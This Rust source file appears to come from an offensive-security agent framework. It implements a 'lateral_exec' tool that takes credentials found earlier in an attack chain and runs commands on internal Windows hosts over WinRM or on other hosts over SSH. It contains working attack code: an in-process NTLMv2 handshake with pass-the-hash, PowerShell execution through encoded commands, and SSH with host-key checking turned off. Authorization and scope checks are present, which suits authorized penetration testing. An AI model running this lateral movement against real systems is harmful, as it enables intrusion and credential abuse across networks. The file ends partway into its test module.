

use crate::ctx::ToolCtx;
use crate::registry::{Tool, ToolOutput};
use serde_json::json;
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, Instant};

use super::ntlm_spray;

const COMMAND_TIMEOUT_SECS: u64 = 60;
const WINRM_PER_REQUEST_SECS: u64 = 15;
const RECEIVE_DEADLINE_SECS: u64 = 45;
const MAX_OUTPUT_BYTES: usize = 256 * 1024;
const MAX_COMMAND_LEN: usize = 8_192;
const MAX_HOST_LEN: usize = 253;
const MAX_USER_LEN: usize = 128;
const MAX_PASSWORD_LEN: usize = 512;
const WSMAN_PATH: &str = "/wsman";
const WINRM_HTTP_PORT: u64 = 5985;
const WINRM_HTTPS_PORT: u64 = 5986;
const SSH_PORT: u64 = 22;
const RECEIVE_POLL_MS: u64 = 150;

const NS_SOAP: &str = "http://www.w3.org/2003/05/soap-envelope";
const NS_ADDRESSING: &str = "http://schemas.xmlsoap.org/ws/2004/08/addressing";
const NS_WSMAN: &str = "http://schemas.dmtf.org/wbem/wsman/1/wsman.xsd";
const NS_SHELL: &str = "http://schemas.dmtf.org/wbem/wsman/1/windows/shell";

const SHELL_RESOURCE_URI: &str =
    "http://schemas.microsoft.com/wbem/wsman/1/windows/shell/cmd";
const ACTION_CREATE: &str = "http://schemas.xmlsoap.org/ws/2004/09/transfer/Create";
const ACTION_COMMAND: &str = "http://schemas.xmlsoap.org/ws/2004/09/transfer/Command";
const ACTION_RECEIVE: &str = "http://schemas.microsoft.com/wbem/wsman/1/windows/shell/Receive";
const ACTION_SIGNAL: &str = "http://schemas.microsoft.com/wbem/wsman/1/windows/shell/Signal";
const ACTION_DELETE: &str = "http://schemas.xmlsoap.org/ws/2004/09/transfer/Delete";
const STATE_DONE: &str =
    "http://schemas.microsoft.com/wbem/wsman/1/windows/shell/CommandState/Done";
const SIGNAL_TERMINATE: &str =
    "http://schemas.microsoft.com/wbem/wsman/1/windows/shell/signal/terminate";

const TOOL: &str = "lateral_exec";

static MSG_SEQ: AtomicU64 = AtomicU64::new(0);

#[derive(Debug, Clone, PartialEq, Eq)]
enum Transport {
    Winrm { https: bool },
    Ssh,
}

enum Cred {
    Password(String),
    Nthash([u8; 16]),
    Key(String),
}

enum NtlmSecret {
    Password(String),
    Nthash([u8; 16]),
}

enum SshAuth {
    Password { passfile: String },
    Key { path: String },
}

pub(crate) struct ExecResult {
    pub(crate) exit_code: Option<i32>,
    pub(crate) stdout: String,
    pub(crate) stderr: String,
    pub(crate) truncated: bool,
}

struct SoapReply {
    status: u16,
    headers: reqwest::header::HeaderMap,
    body: String,
    evidence_id: Option<i64>,
}

pub struct LateralExec;

impl Tool for LateralExec {
    fn name(&self) -> &'static str {
        TOOL
    }

    fn description(&self) -> &'static str {
        "Execute ONE command on an internal host using a credential already discovered in \
         this flow: this tool is the LAST HOP of an ad_graph chain. Run `ad_graph` \
         action=paths first - its paths output tells you which credential (user + password \
         or NT hash) grants access to which host, then pass that exact credential here. \
         Transports: winrm = WS-Management SOAP over 5985 (http) or 5986 (https with \
         https=true), full NTLMv2 handshake in-process (type-1 / type-2 / type-3, \
         pass-the-hash via nthash), command runs through `powershell.exe -NoLogo \
         -NonInteractive -NoProfile -EncodedCommand <base64 UTF-16LE>`; ssh = the host \
         `ssh` binary through the sandboxed, audited runner, so `ssh` must be on the \
         operator allowlist (LANTERN_ALLOWLIST) - password auth additionally needs \
         `sshpass` allowlisted and installed (the password goes to sshpass via a 0600 \
         file, never the argv), key auth passes `identity_file` and runs with BatchMode. \
         An NT hash is winrm-only; a key file is ssh-only. Authorization reference \
         required, command restricted to printable ASCII (no control characters), output \
         capped at 256 KiB, hard 60s timeout, every SOAP/protocol exchange captured as \
         evidence."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "authorization": {"type": "string", "description": "engagement reference (e.g. 'ERO-2026-114, operator approval in-session')"},
                "target_host": {"type": "string", "description": "hostname or IP of the hop target, bare (no scheme), must be in scope"},
                "transport": {"type": "string", "enum": ["winrm", "ssh"], "description": "winrm (WS-Management + NTLMv2) or ssh (allowlisted host binary)"},
                "user": {"type": "string", "description": "account for the hop; `DOMAIN\\\\user` for winrm (domain falls back to the type-2 target)"},
                "password": {"type": "string", "description": "password for the account"},
                "nthash": {"type": "string", "description": "NT hash, 32 hex characters (winrm only, pass-the-hash)"},
                "identity_file": {"type": "string", "description": "path to a private key (ssh only, key auth with BatchMode=yes)"},
                "command": {"type": "string", "description": "the command to execute; printable ASCII, single line"},
                "port": {"type": "integer", "description": "default 5985/5986 for winrm (with https) or 22 for ssh"},
                "https": {"type": "boolean", "description": "winrm only: WS-Management over TLS, default false"}
            },
            "required": ["authorization", "target_host", "transport", "user", "command"]
        })
    }

    fn requires_offensive(&self) -> bool {
        true
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let auth = super::str_field(&input, "authorization")?;
            if auth.trim().len() < 6 {
                anyhow::bail!(
                    "a real authorization reference is required (engagement id or operator \
                     approval); executing commands on an internal host without a recorded \
                     mandate is not permitted"
                );
            }
            let target = super::str_field(&input, "target_host")?;
            validate_target(&target)?;
            ctx.check_scope(&target)?;
            let transport_str = super::str_field(&input, "transport")?;
            let transport = match transport_str.as_str() {
                "winrm" => Transport::Winrm {
                    https: input.get("https").and_then(|v| v.as_bool()).unwrap_or(false),
                },
                "ssh" => Transport::Ssh,
                other => anyhow::bail!("unknown transport `{other}`; use winrm or ssh"),
            };
            let user = super::str_field(&input, "user")?;
            validate_user(&user)?;
            let command = super::str_field(&input, "command")?;
            validate_command(&command)?;
            let cred = parse_cred(&input, &transport)?;
            ctx.note_network_op()?;
            let port = match (&transport, &cred) {
                (Transport::Winrm { https }, _) if *https => {
                    super::opt_u64(&input, "port", WINRM_HTTPS_PORT).clamp(1, 65_535)
                }
                (Transport::Winrm { .. }, _) => {
                    super::opt_u64(&input, "port", WINRM_HTTP_PORT).clamp(1, 65_535)
                }
                (Transport::Ssh, _) => super::opt_u64(&input, "port", SSH_PORT).clamp(1, 65_535),
            };

            let started = Instant::now();
            let run = tokio::time::timeout(
                Duration::from_secs(COMMAND_TIMEOUT_SECS),
                dispatch(ctx, &transport, &cred, &target, port, &user, &command),
            )
            .await;

            match run {
                Err(_) => Ok(ToolOutput::failed(format!(
                    "lateral_exec {user}@{target}:{port} timed out after {COMMAND_TIMEOUT_SECS}s"
                ))),
                Ok(Err(e)) => Ok(ToolOutput::new(
                    format!("lateral_exec {user}@{target}:{port} failed: {e}"),
                    json!({
                        "authorization": auth,
                        "transport": transport_str,
                        "target": target,
                        "port": port,
                        "user": user,
                        "ok": false,
                        "error": e.to_string(),
                    }),
                    false,
                )),
                Ok(Ok((res, evidence))) => {
                    let summary = format!(
                        "lateral_exec {transport_str} {user}@{target}:{port}: exit {}, {} stdout bytes, {} stderr bytes, evidence id(s) {:?}",
                        res.exit_code.map(|c| c.to_string()).unwrap_or_else(|| "unknown".into()),
                        res.stdout.len(),
                        res.stderr.len(),
                        evidence,
                    );
                    Ok(ToolOutput::ok(
                        summary,
                        json!({
                            "authorization": auth,
                            "transport": transport_str,
                            "target": target,
                            "port": port,
                            "user": user,
                            "exit_code": res.exit_code,
                            "stdout": res.stdout,
                            "stderr": res.stderr,
                            "truncated": res.truncated,
                            "duration_ms": started.elapsed().as_millis() as u64,
                            "evidence_ids": evidence,
                            "graph_note": "credential-host pairing came from ad_graph paths; this run executed the last hop",
                        }),
                    ))
                }
            }
        })
    }
}

async fn dispatch(
    ctx: &ToolCtx,
    transport: &Transport,
    cred: &Cred,
    target: &str,
    port: u64,
    user: &str,
    command: &str,
) -> anyhow::Result<(ExecResult, Vec<i64>)> {
    match (transport, cred) {
        (Transport::Winrm { https }, Cred::Password(p)) => {
            winrm_run(ctx, target, port, *https, user, &NtlmSecret::Password(p.clone()), command)
                .await
        }
        (Transport::Winrm { https }, Cred::Nthash(h)) => {
            winrm_run(ctx, target, port, *https, user, &NtlmSecret::Nthash(*h), command).await
        }
        (Transport::Ssh, cred) => ssh_run(ctx, target, port, user, cred, command).await,
        (Transport::Winrm { .. }, Cred::Key(_)) => {
            anyhow::bail!("identity_file only applies to the ssh transport")
        }
    }
}

pub(crate) async fn winrm_exec(
    ctx: &ToolCtx,
    input: &serde_json::Value,
    host: &str,
    command: &str,
) -> anyhow::Result<ExecResult> {
    validate_target(host)?;
    ctx.check_scope(host)?;
    let https = input.get("https").and_then(|v| v.as_bool()).unwrap_or(false);
    let transport = Transport::Winrm { https };
    let user = super::str_field(input, "user")?;
    validate_user(&user)?;
    validate_command(command)?;
    let cred = parse_cred(input, &transport)?;
    ctx.note_network_op()?;
    let default_port = if https {
        WINRM_HTTPS_PORT
    } else {
        WINRM_HTTP_PORT
    };
    let port = super::opt_u64(input, "port", default_port).clamp(1, 65_535);
    let (res, _evidence) = dispatch(ctx, &transport, &cred, host, port, &user, command).await?;
    Ok(res)
}

fn validate_target(target: &str) -> anyhow::Result<()> {
    if target.is_empty() {
        anyhow::bail!("target_host is empty");
    }
    if target.len() > MAX_HOST_LEN {
        anyhow::bail!("target_host exceeds {MAX_HOST_LEN} characters");
    }
    if target.contains("://") {
        anyhow::bail!("target_host must be a bare hostname or IP, not a URL: {target}");
    }
    if !target
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-' || c == '_')
    {
        anyhow::bail!(
            "target_host may only contain letters, digits, dots, hyphens and underscores: {target}"
        );
    }
    if target.starts_with('.') || target.ends_with('.') || target.contains("..") {
        anyhow::bail!("target_host has an empty or malformed label: {target}");
    }
    Ok(())
}

fn validate_user(user: &str) -> anyhow::Result<()> {
    if user.len() > MAX_USER_LEN {
        anyhow::bail!("user exceeds {MAX_USER_LEN} characters");
    }
    if let Some(c) = user.chars().find(|c| c.is_control()) {
        anyhow::bail!("user contains control character U+{:04X}", c as u32);
    }
    Ok(())
}

fn validate_command(command: &str) -> anyhow::Result<()> {
    if command.is_empty() {
        anyhow::bail!("command is empty");
    }
    if command.len() > MAX_COMMAND_LEN {
        anyhow::bail!("command exceeds {MAX_COMMAND_LEN} bytes");
    }
    if let Some(c) = command.chars().find(|c| c.is_control()) {
        anyhow::bail!(
            "command contains control character U+{:04X}; pass a single-line command",
            c as u32
        );
    }
    Ok(())
}

fn validate_password(password: &str) -> anyhow::Result<()> {
    if password.len() > MAX_PASSWORD_LEN {
        anyhow::bail!("password exceeds {MAX_PASSWORD_LEN} bytes");
    }
    if password.chars().any(|c| c.is_control()) {
        anyhow::bail!("password contains control characters");
    }
    Ok(())
}

fn parse_cred(input: &serde_json::Value, transport: &Transport) -> anyhow::Result<Cred> {
    let password = super::opt_str_field(input, "password");
    let nthash = super::opt_str_field(input, "nthash");
    let key = super::opt_str_field(input, "identity_file");
    let provided = [password.is_some(), nthash.is_some(), key.is_some()]
        .into_iter()
        .filter(|b| *b)
        .count();
    if provided != 1 {
        anyhow::bail!(
            "provide exactly one credential source: password, nthash (winrm pass-the-hash) or identity_file (ssh key auth)"
        );
    }
    if let Some(hash) = nthash {
        if *transport == Transport::Ssh {
            anyhow::bail!("an NT hash only applies to the winrm transport; ssh needs a password or identity_file");
        }
        let normalized = hash.trim().trim_start_matches(':').to_ascii_lowercase();
        if normalized.len() != 32 || !normalized.chars().all(|c| c.is_ascii_hexdigit()) {
            anyhow::bail!("nthash must be 32 hex characters, got `{hash}`");
        }
        let mut bytes = [0u8; 16];
        for (i, byte) in bytes.iter_mut().enumerate() {
            *byte = u8::from_str_radix(&normalized[i * 2..i * 2 + 2], 16)?;
        }
        return Ok(Cred::Nthash(bytes));
    }
    if let Some(path) = key {
        if matches!(transport, Transport::Winrm { .. }) {
            anyhow::bail!("identity_file only applies to the ssh transport");
        }
        if path.contains(char::is_control) || path.contains("..") {
            anyhow::bail!("identity_file must be a plain path without control characters: {path}");
        }
        if !std::path::Path::new(&path).is_file() {
            anyhow::bail!("identity_file not found: {path}");
        }
        return Ok(Cred::Key(path));
    }
    let password = password.unwrap();
    validate_password(&password)?;
    Ok(Cred::Password(password))
}

fn message_id() -> String {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos() as u64;
    let mut n = nanos
        ^ MSG_SEQ
            .fetch_add(1, Ordering::Relaxed)
            .wrapping_mul(0x9e37_79b9_7f4a_7c15);
    let mut raw = [0u8; 16];
    for byte in raw.iter_mut() {
        n = n.wrapping_mul(0x100_0000_01b3).wrapping_add(1);
        *byte = (n >> 33) as u8;
    }
    format!("urn:uuid:{}", hex::encode(raw))
}

fn xml_escape(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&apos;"),
            other => out.push(other),
        }
    }
    out
}

fn envelope(to: &str, action: &str, resource_uri: &str, selectors: &str, body: &str) -> String {
    format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<s:Envelope xmlns:s="{ns_soap}" xmlns:a="{ns_addr}" xmlns:w="{ns_wsman}" xmlns:rsp="{ns_shell}">
  <s:Header>
    <a:To>{to}</a:To>
    <a:ReplyTo><a:Address mustUnderstand="true">{ns_addr}/role/anonymous</a:Address></a:ReplyTo>
    <a:Action s:mustUnderstand="true">{action}</a:Action>
    <w:MaxEnvelopeSize s:mustUnderstand="true">512000</w:MaxEnvelopeSize>
    <a:MessageID>{mid}</a:MessageID>
    <w:OperationTimeout>PT60S</w:OperationTimeout>
    <w:Locale xml:lang="en-US" s:mustUnderstand="false"/>
    <p:DataLocale xml:lang="en-US" s:mustUnderstand="false" xmlns:p="http://schemas.microsoft.com/wbem/wsman/1/wsman.xsd"/>
    <w:OptionSet s:mustUnderstand="true">
      <w:Option Name="WINRS_NOPROFILE">TRUE</w:Option>
      <w:Option Name="WINRS_CODEPAGE">65001</w:Option>
    </w:OptionSet>
    {selectors}
    <w:ResourceURI s:mustUnderstand="true">{resource_uri}</w:ResourceURI>
  </s:Header>
  <s:Body>{body}</s:Body>
</s:Envelope>"#,
        ns_soap = NS_SOAP,
        ns_addr = NS_ADDRESSING,
        ns_wsman = NS_WSMAN,
        ns_shell = NS_SHELL,
        to = xml_escape(to),
        action = action,
        mid = message_id(),
        selectors = selectors,
        resource_uri = resource_uri,
        body = body,
    )
}

fn selector(name: &str, value: &str) -> String {
    format!(
        r#"<w:Selector Name="{name}">{}</w:Selector>"#,
        xml_escape(value)
    )
}

fn create_body() -> String {
    "<rsp:Shell><rsp:InputStreams>stdin</rsp:InputStreams><rsp:OutputStreams>stdout stderr</rsp:OutputStreams></rsp:Shell>".to_string()
}

fn command_body(cmdline: &str) -> String {
    format!(
        "<rsp:CommandLine><rsp:Command>{}</rsp:Command></rsp:CommandLine>",
        xml_escape(cmdline)
    )
}

fn receive_body(command_id: &str) -> String {
    format!(
        r#"<rsp:Receive><rsp:DesiredStream CommandId="{}">stdout stderr</rsp:DesiredStream></rsp:Receive>"#,
        xml_escape(command_id)
    )
}

fn signal_body() -> String {
    format!("<rsp:Signal><rsp:Code>{SIGNAL_TERMINATE}</rsp:Code></rsp:Signal>")
}

fn encode_powershell(command: &str) -> String {
    let utf16le: Vec<u8> = command.encode_utf16().flat_map(u16::to_le_bytes).collect();
    super::browser_cdp::base64_encode(&utf16le)
}

fn powershell_command(command: &str) -> String {
    format!(
        "powershell.exe -NoLogo -NonInteractive -NoProfile -EncodedCommand {}",
        encode_powershell(command)
    )
}

fn scan_elements(xml: &str, local: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    let mut i = 0usize;
    while let Some(rel) = xml[i..].find('<') {
        let at = i + rel;
        let rest = &xml[at + 1..];
        if rest.starts_with('/') || rest.starts_with('?') || rest.starts_with('!') {
            i = at + 1;
            continue;
        }
        let Some(end_rel) = rest.find('>') else {
            break;
        };
        let raw_tag = &rest[..end_rel];
        let self_closing = raw_tag.ends_with('/');
        let tag = raw_tag.trim_end_matches('/');
        let name_end = tag
            .find(|c: char| c.is_whitespace())
            .unwrap_or(tag.len());
        let name = &tag[..name_end];
        let local_name = name.rsplit(':').next().unwrap_or(name);
        if local_name != local {
            i = at + 1 + end_rel;
            continue;
        }
        let attrs = tag[name_end..].trim().to_string();
        if self_closing {
            out.push((attrs, String::new()));
            i = at + 1 + end_rel;
            continue;
        }
        let close = format!("</{name}>");
        let inner_start = at + 1 + end_rel + 1;
        let Some(close_at) = xml[inner_start..].find(&close).map(|c| inner_start + c) else {
            i = at + 1 + end_rel;
            continue;
        };
        out.push((attrs, xml[inner_start..close_at].to_string()));
        i = close_at + close.len();
    }
    out
}

fn xml_attr(attrs: &str, name: &str) -> Option<String> {
    let needle = format!("{name}=\"");
    let at = attrs.find(&needle)? + needle.len();
    let end = attrs[at..].find('"')? + at;
    Some(attrs[at..end].to_string())
}

fn element_text(xml: &str, local: &str) -> Option<String> {
    scan_elements(xml, local)
        .into_iter()
        .next()
        .map(|(_, text)| text)
}

fn shell_id_from_create(xml: &str) -> Option<String> {
    if let Some(id) = element_text(xml, "ShellId") {
        return Some(id);
    }
    scan_elements(xml, "Selector")
        .into_iter()
        .find(|(attrs, _)| xml_attr(attrs, "Name").as_deref() == Some("ShellId"))
        .map(|(_, text)| text)
}

struct ReceiveChunk {
    stdout: Vec<u8>,
    stderr: Vec<u8>,
    done: bool,
    exit_code: Option<i32>,
}

fn parse_receive(xml: &str) -> ReceiveChunk {
    let mut chunk = ReceiveChunk {
        stdout: Vec::new(),
        stderr: Vec::new(),
        done: false,
        exit_code: None,
    };
    for (attrs, text) in scan_elements(xml, "Stream") {
        let decoded = ntlm_spray::base64_decode(&text).unwrap_or_default();
        match xml_attr(&attrs, "Name").as_deref() {
            Some("stdout") => chunk.stdout.extend_from_slice(&decoded),
            Some("stderr") => chunk.stderr.extend_from_slice(&decoded),
            _ => {}
        }
    }
    for (attrs, _) in scan_elements(xml, "CommandState") {
        let state = xml_attr(&attrs, "State").unwrap_or_default();
        if state == STATE_DONE || state.ends_with("/Done") {
            chunk.done = true;
            chunk.exit_code = xml_attr(&attrs, "ExitCode").and_then(|v| v.parse().ok());
        }
    }
    chunk
}

fn redact_auth(auth: &str) -> String {
    match auth.split_once(' ') {
        Some((scheme, _)) => format!("{scheme} <redacted>"),
        None => auth.to_string(),
    }
}

async fn winrm_post(
    ctx: &ToolCtx,
    url: &str,
    body: &str,
    auth: Option<&str>,
) -> anyhow::Result<SoapReply> {
    let mut request = reqwest::Request::new(reqwest::Method::POST, url.parse()?);
    *request.timeout_mut() = Some(Duration::from_secs(WINRM_PER_REQUEST_SECS));
    request.headers_mut().insert(
        reqwest::header::CONTENT_TYPE,
        reqwest::header::HeaderValue::from_static("application/soap+xml;charset=UTF-8"),
    );
    if let Some(auth) = auth {
        request.headers_mut().insert(
            reqwest::header::AUTHORIZATION,
            reqwest::header::HeaderValue::from_str(auth)?,
        );
    }
    *request.body_mut() = Some(body.to_string().into());
    let sent = ctx.send_http(request, false).await?;
    let status = sent.response.status().as_u16();
    let headers = sent.response.headers().clone();
    let text = sent.response.text().await.unwrap_or_default();
    let evidence_id = ctx
        .capture_http(
            TOOL,
            "POST",
            url,
            json!({
                "Content-Type": "application/soap+xml;charset=UTF-8",
                "Authorization": auth.map(redact_auth).unwrap_or_default(),
            }),
            body,
            status as i64,
            super::headers_json(&headers),
            &text,
            "application/soap+xml",
            false,
        )
        .ok()
        .flatten();
    Ok(SoapReply {
        status,
        headers,
        body: text,
        evidence_id,
    })
}

fn split_user(user_spec: &str) -> (String, String) {
    match user_spec.split_once('\\') {
        Some((domain, user)) => (domain.to_string(), user.to_string()),
        None => (String::new(), user_spec.to_string()),
    }
}

async fn winrm_post_auth(
    ctx: &ToolCtx,
    url: &str,
    body: &str,
    user_spec: &str,
    secret: &NtlmSecret,
    evidence: &mut Vec<i64>,
) -> anyhow::Result<SoapReply> {
    let type1 = ntlm_spray::build_type1();
    let first = winrm_post(
        ctx,
        url,
        body,
        Some(&format!("NTLM {}", super::browser_cdp::base64_encode(&type1))),
    )
    .await?;
    if let Some(id) = first.evidence_id {
        evidence.push(id);
    }
    if first.status == 200 {
        return Ok(first);
    }
    if first.status != 401 {
        anyhow::bail!(
            "WinRM endpoint answered HTTP {} instead of a 401 NTLM challenge at {url}",
            first.status
        );
    }
    let Some(token) = ntlm_spray::extract_ntlm_challenge(&first.headers) else {
        anyhow::bail!("no WWW-Authenticate: NTLM challenge from {url}");
    };
    let raw2 = ntlm_spray::base64_decode(&token)?;
    let type2 = ntlm_spray::parse_type2(&raw2)?;
    let (supplied_domain, user) = split_user(user_spec);
    let domain = if supplied_domain.is_empty() {
        ntlm_spray::target_domain(&type2).unwrap_or_default()
    } else {
        supplied_domain
    };
    let blob = ntlm_spray::build_client_blob(type2.timestamp, &type2.target_info, 0);
    let v2hash = match secret {
        NtlmSecret::Password(password) => ntlm_spray::ntlmv2_hash(&user, &domain, password),
        NtlmSecret::Nthash(hash) => ntlm_spray::ntlmv2_hash_with_key(&user, &domain, hash),
    };
    let type3 = ntlm_spray::build_type3_v2(&user, &domain, &v2hash, &type2.challenge, &blob);
    let second = winrm_post(
        ctx,
        url,
        body,
        Some(&format!(
            "NTLM {}",
            super::browser_cdp::base64_encode(&type3)
        )),
    )
    .await?;
    if let Some(id) = second.evidence_id {
        evidence.push(id);
    }
    if second.status == 401 {
        anyhow::bail!("NTLM authentication rejected for {user_spec} on {url}");
    }
    Ok(second)
}

fn cap_str(text: &str, cap: usize) -> String {
    if text.len() <= cap {
        return text.to_string();
    }
    let mut end = cap;
    while end > 0 && !text.is_char_boundary(end) {
        end -= 1;
    }
    text[..end].to_string()
}

async fn winrm_run(
    ctx: &ToolCtx,
    host: &str,
    port: u64,
    https: bool,
    user: &str,
    secret: &NtlmSecret,
    command: &str,
) -> anyhow::Result<(ExecResult, Vec<i64>)> {
    let scheme = if https { "https" } else { "http" };
    let url = format!("{scheme}://{host}:{port}{WSMAN_PATH}");
    let mut evidence: Vec<i64> = Vec::new();

    let open_env = envelope(&url, ACTION_CREATE, SHELL_RESOURCE_URI, "", &create_body());
    let opened = winrm_post_auth(ctx, &url, &open_env, user, secret, &mut evidence).await?;
    if opened.status != 200 {
        anyhow::bail!("shell create failed with HTTP {}", opened.status);
    }
    let shell_id = shell_id_from_create(&opened.body)
        .ok_or_else(|| anyhow::anyhow!("no ShellId in create response from {url}"))?;

    let cmd_env = envelope(
        &url,
        ACTION_COMMAND,
        SHELL_RESOURCE_URI,
        &selector("ShellId", &shell_id),
        &command_body(&powershell_command(command)),
    );
    let commanded = winrm_post_auth(ctx, &url, &cmd_env, user, secret, &mut evidence).await?;
    if commanded.status != 200 {
        anyhow::bail!("command dispatch failed with HTTP {}", commanded.status);
    }
    let command_id = element_text(&commanded.body, "CommandId")
        .ok_or_else(|| anyhow::anyhow!("no CommandId in command response from {url}"))?;

    let recv_env = envelope(
        &url,
        ACTION_RECEIVE,
        SHELL_RESOURCE_URI,
        &selector("ShellId", &shell_id),
        &receive_body(&command_id),
    );
    let mut stdout: Vec<u8> = Vec::new();
    let mut stderr: Vec<u8> = Vec::new();
    let mut truncated = false;
    let mut done = false;
    let mut exit_code = None;
    let deadline = Instant::now() + Duration::from_secs(RECEIVE_DEADLINE_SECS);
    while !done {
        if Instant::now() > deadline {
            truncated = true;
            break;
        }
        let reply = winrm_post_auth(ctx, &url, &recv_env, user, secret, &mut evidence).await?;
        if reply.status != 200 {
            anyhow::bail!("receive failed with HTTP {}", reply.status);
        }
        let chunk = parse_receive(&reply.body);
        stdout.extend_from_slice(&chunk.stdout);
        stderr.extend_from_slice(&chunk.stderr);
        if chunk.done {
            done = true;
            exit_code = chunk.exit_code;
        } else {
            tokio::time::sleep(Duration::from_millis(RECEIVE_POLL_MS)).await;
        }
        if stdout.len() + stderr.len() > MAX_OUTPUT_BYTES {
            truncated = true;
            break;
        }
    }

    let signal_env = envelope(
        &url,
        ACTION_SIGNAL,
        SHELL_RESOURCE_URI,
        &format!(
            "{}{}",
            selector("ShellId", &shell_id),
            selector("CommandId", &command_id)
        ),
        &signal_body(),
    );
    let _ = winrm_post_auth(ctx, &url, &signal_env, user, secret, &mut evidence).await;
    let delete_env = envelope(
        &url,
        ACTION_DELETE,
        SHELL_RESOURCE_URI,
        &selector("ShellId", &shell_id),
        "",
    );
    let _ = winrm_post_auth(ctx, &url, &delete_env, user, secret, &mut evidence).await;

    Ok((
        ExecResult {
            exit_code,
            stdout: cap_str(&String::from_utf8_lossy(&stdout), MAX_OUTPUT_BYTES),
            stderr: cap_str(&String::from_utf8_lossy(&stderr), MAX_OUTPUT_BYTES),
            truncated,
        },
        evidence,
    ))
}

fn ssh_argv(user: &str, host: &str, port: u64, command: &str, auth: &SshAuth) -> Vec<String> {
    let mut argv: Vec<String> = Vec::new();
    match auth {
        SshAuth::Password { .. } => {
            argv.push("-o".into());
            argv.push("PreferredAuthentications=password".into());
            argv.push("-o".into());
            argv.push("NumberOfPasswordPrompts=1".into());
        }
        SshAuth::Key { path } => {
            argv.push("-i".into());
            argv.push(path.clone());
            argv.push("-o".into());
            argv.push("BatchMode=yes".into());
        }
    }
    for option in [
        "ConnectTimeout=10",
        "StrictHostKeyChecking=no",
        "UserKnownHostsFile=/dev/null",
        "LogLevel=ERROR",
    ] {
        argv.push("-o".into());
        argv.push(option.into());
    }
    argv.push("-p".into());
    argv.push(port.to_string());
    argv.push(format!("{user}@{host}"));
    argv.push(command.to_string());
    argv
}

async fn ssh_run(
    ctx: &ToolCtx,
    host: &str,
    port: u64,
    user: &str,
    cred: &Cred,
    command: &str,
) -> anyhow::Result<(ExecResult, Vec<i64>)> {
    if !ctx.config.allowlist.iter().any(|a| a == "ssh") {
        anyhow::bail!(
            "`ssh` is not on the operator allowlist; add `ssh` to LANTERN_ALLOWLIST to enable the ssh transport"
        );
    }
    let auth = match cred {
        Cred::Password(password) => {
            if !ctx.config.allowlist.iter().any(|a| a == "sshpass")
                || !crate::exec::binary_installed("sshpass", &ctx.config.restricted_path)
            {
                anyhow::bail!(
                    "password auth needs `sshpass` on the operator allowlist and installed; alternatively pass `identity_file` for key auth"
                );
            }
            let passfile = ctx.workdir.join(format!("lateral-sshpass-{}", std::process::id()));
            std::fs::write(&passfile, password.as_bytes())?;
            use std::os::unix::fs::PermissionsExt;
            let _ = std::fs::set_permissions(&passfile, std::fs::Permissions::from_mode(0o600));
            SshAuth::Password {
                passfile: passfile.display().to_string(),
            }
        }
        Cred::Key(path) => SshAuth::Key { path: path.clone() },
        Cred::Nthash(_) => {
            anyhow::bail!("an NT hash only applies to the winrm transport; ssh needs a password or identity_file")
        }
    };
    let (binary, mut args) = match &auth {
        SshAuth::Password { passfile } => ("sshpass", vec!["-f".to_string(), passfile.clone()]),
        SshAuth::Key { .. } => ("ssh", Vec::new()),
    };
    if let SshAuth::Key { path } = &auth {
        args.push("-i".into());
        args.push(path.clone());
    }
    args.extend(ssh_argv(user, host, port, command, &auth));
    let outcome = crate::exec::run(
        crate::exec::ExecRequest {
            tool: TOOL,
            binary,
            args: &args,
            timeout: Duration::from_secs(COMMAND_TIMEOUT_SECS.saturating_sub(5)),
            max_output_bytes: MAX_OUTPUT_BYTES as u64,
            offensive: true,
            resolved_ips: &[],
        },
        ctx,
    )
    .await;
    if let SshAuth::Password { passfile } = &auth {
        let _ = std::fs::remove_file(passfile);
    }
    let outcome = outcome?;
    let evidence_id = ctx
        .capture_protocol(
            TOOL,
            &format!("ssh://{user}@{host}:{port}"),
            command,
            &outcome.combined(MAX_OUTPUT_BYTES),
        )
        .ok()
        .flatten();
    Ok((
        ExecResult {
            exit_code: outcome.exit_code,
            stdout: cap_str(&outcome.stdout, MAX_OUTPUT_BYTES),
            stderr: cap_str(&outcome.stderr, MAX_OUTPUT_BYTES),
            truncated: outcome.truncated || outcome.timed_out,
        },
        evidence_id.into_iter().collect(),
    ))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tools::browser_cdp::base64_encode;

    const STUB_DOMAIN: &str = "CORP";
    const STUB_PASSWORD: &str = "CorrectPassword";
    const STUB_CHALLENGE: [u8; 8] = [0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88];
    const STUB_TIMESTAMP: [u8; 8] = [0x40, 0x54, 0x0d, 0x00, 0x34, 0x0a, 0xd2, 0x01];
    const SHELL_ID: &str = "02CC55B8-1111-2222-3333-444455556666";
    const COMMAND_ID: &str = "9A4E0C6D-aaaa-bbbb-cccc-ddddeeeeffff";

    fn decode_utf16le(bytes: &[u8]) -> String {
        let units: Vec<u16> = bytes
            .chunks_exact(2)
            .map(|c| u16::from_le_bytes([c[0], c[1]]))
            .collect();
        String::from_utf16_lossy(&units)
    }

    fn assert_balanced(xml: &str) {
        let mut stack: Vec<String> = Vec::new();
        let mut rest = xml;
        while let Some(at) = rest.find('<') {
            let after = &rest[at + 1..];
            let end = after.find('>').expect("unclosed tag marker");
            let tag = &after[..end];
            if let Some(name) = tag.strip_prefix('/') {
                let name = name.trim().to_string();
                let top = stack
                    .pop()
                    .unwrap_or_else(|| panic!("closing </{name}> with empty stack in\n{xml}"));
                assert_eq!(top, name, "mismatched close in\n{xml}");
            } else if tag.starts_with('?') || tag.starts_with('!') {
            } else if tag.ends_with('/') {
            } else {
                let name = tag.split_whitespace().next().unwrap_or(tag).to_string();
                stack.push(name);
            }
            rest = &after[end + 1..];
        }
        assert!(stack.is_empty(), "unclosed tags {stack:?} in\n{xml}");
    }

    #[test]
